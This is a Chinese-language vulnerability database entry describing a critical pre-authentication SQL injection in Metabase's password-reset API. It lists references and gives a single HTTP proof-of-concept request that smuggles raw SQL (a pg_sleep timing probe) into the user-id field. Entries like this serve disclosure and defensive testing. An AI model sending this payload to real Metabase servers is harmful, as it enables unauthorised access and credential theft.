---
title: Metabase SQL注入致远程代码执行漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: metabase
product: Metabase
published: '2026-08-10 16:02:06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/96ff18c5-4d72-45b7-ae9f-9ff4e9e0affd
biupoc_url: https://poc.biu.life/ti/ifROcirbC13PQAg32LuwDnfsqzlrtsJ0gyccSHsh2gbpGUgb3aHEb6MEzkUfXfe_U9r2ICVLqlo2feb1FXayeSkR_C7w5Rcu
references:
- https://github.com/metabase/metabase/security/advisories/GHSA-vwf4-m7j8-wcjf
- https://github.com/metabase/metabase/security/advisories/GHSA-p7w3-9m58-rq83
- https://github.com/metabase/metabase/security/advisories/GHSA-fppj-vcm3-w229
- https://www.assetnote.io/resources/research/chaining-our-way-to-pre-auth-rce-in-metabase-cve-2023-38646/
- https://www.metabase.com/blog/vulnerability-post-mortem
- https://www.ox.security/blog/3-years-later-cve-2023-38646-still-haunts-thousands-of-metabase-deployments/
- https://hakaisecurity.io/en-cve-2026-33725-technical-analysis-and-proof-of-concept/research-blog/
- https://cn-sec.com/archives/1929253.html
- https://cn-sec.com/archives/1931479.html
- https://github.com/metabase/metabase/security/advisories/GHSA-gqpj-wcr3-p88v
- https://www.metabase.com/blog/vulnerability-advisory-h2
- https://cn-sec.com/archives/1918683.html
- https://lyrie.ai/research/research/2026-04-27-metabase-h2-injection-rce
- https://basefortify.eu/cve_reports/2026/03/cve-2026-33725.html
---

# Metabase SQL注入致远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ifROcirbC13PQAg32LuwDnfsqzlrtsJ0gyccSHsh2gbpGUgb3aHEb6MEzkUfXfe_U9r2ICVLqlo2feb1FXayeSkR_C7w5Rcu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：Metabase
- **收录日期**：2026-08-10 16:02:06
- **PoC 状态**：Public

## 描述

Metabase 存在一个严重的预认证SQL注入漏洞（CVSS 3.1评分：10.0）。该漏洞位于 /api/session/reset_password 端点，未经身份验证的远程攻击者可利用此漏洞向Metabase应用数据库注入任意SQL代码。成功利用可实现权限提升，直接获取实例管理员访问权限，进而导致敏感数据泄露（包括已连接数据库的存储凭据）、应用配置篡改及任意数据导出。目前该漏洞已被检测到在野利用，属于高风险。

## PoC

```http
POST /api/session/reset_password HTTP/1.1
Host: 
Content-Type: application/json

{"token":"test","password":"test@123Q","user-id":{"select":{"raw":"(SELECT pg_sleep(5))"}}}
```

独立文件：[`pocs/2026/2026_metabase-sql注入致远程代码执行漏洞.http`](../../pocs/2026/2026_metabase-sql注入致远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/96ff18c5-4d72-45b7-ae9f-9ff4e9e0affd
- https://github.com/metabase/metabase/security/advisories/GHSA-vwf4-m7j8-wcjf
- https://github.com/metabase/metabase/security/advisories/GHSA-p7w3-9m58-rq83
- https://github.com/metabase/metabase/security/advisories/GHSA-fppj-vcm3-w229
- https://www.assetnote.io/resources/research/chaining-our-way-to-pre-auth-rce-in-metabase-cve-2023-38646/
- https://www.metabase.com/blog/vulnerability-post-mortem
- https://www.ox.security/blog/3-years-later-cve-2023-38646-still-haunts-thousands-of-metabase-deployments/
- https://hakaisecurity.io/en-cve-2026-33725-technical-analysis-and-proof-of-concept/research-blog/
- https://cn-sec.com/archives/1929253.html
- https://cn-sec.com/archives/1931479.html
- https://github.com/metabase/metabase/security/advisories/GHSA-gqpj-wcr3-p88v
- https://www.metabase.com/blog/vulnerability-advisory-h2
- https://cn-sec.com/archives/1918683.html
- https://lyrie.ai/research/research/2026-04-27-metabase-h2-injection-rce
- https://basefortify.eu/cve_reports/2026/03/cve-2026-33725.html
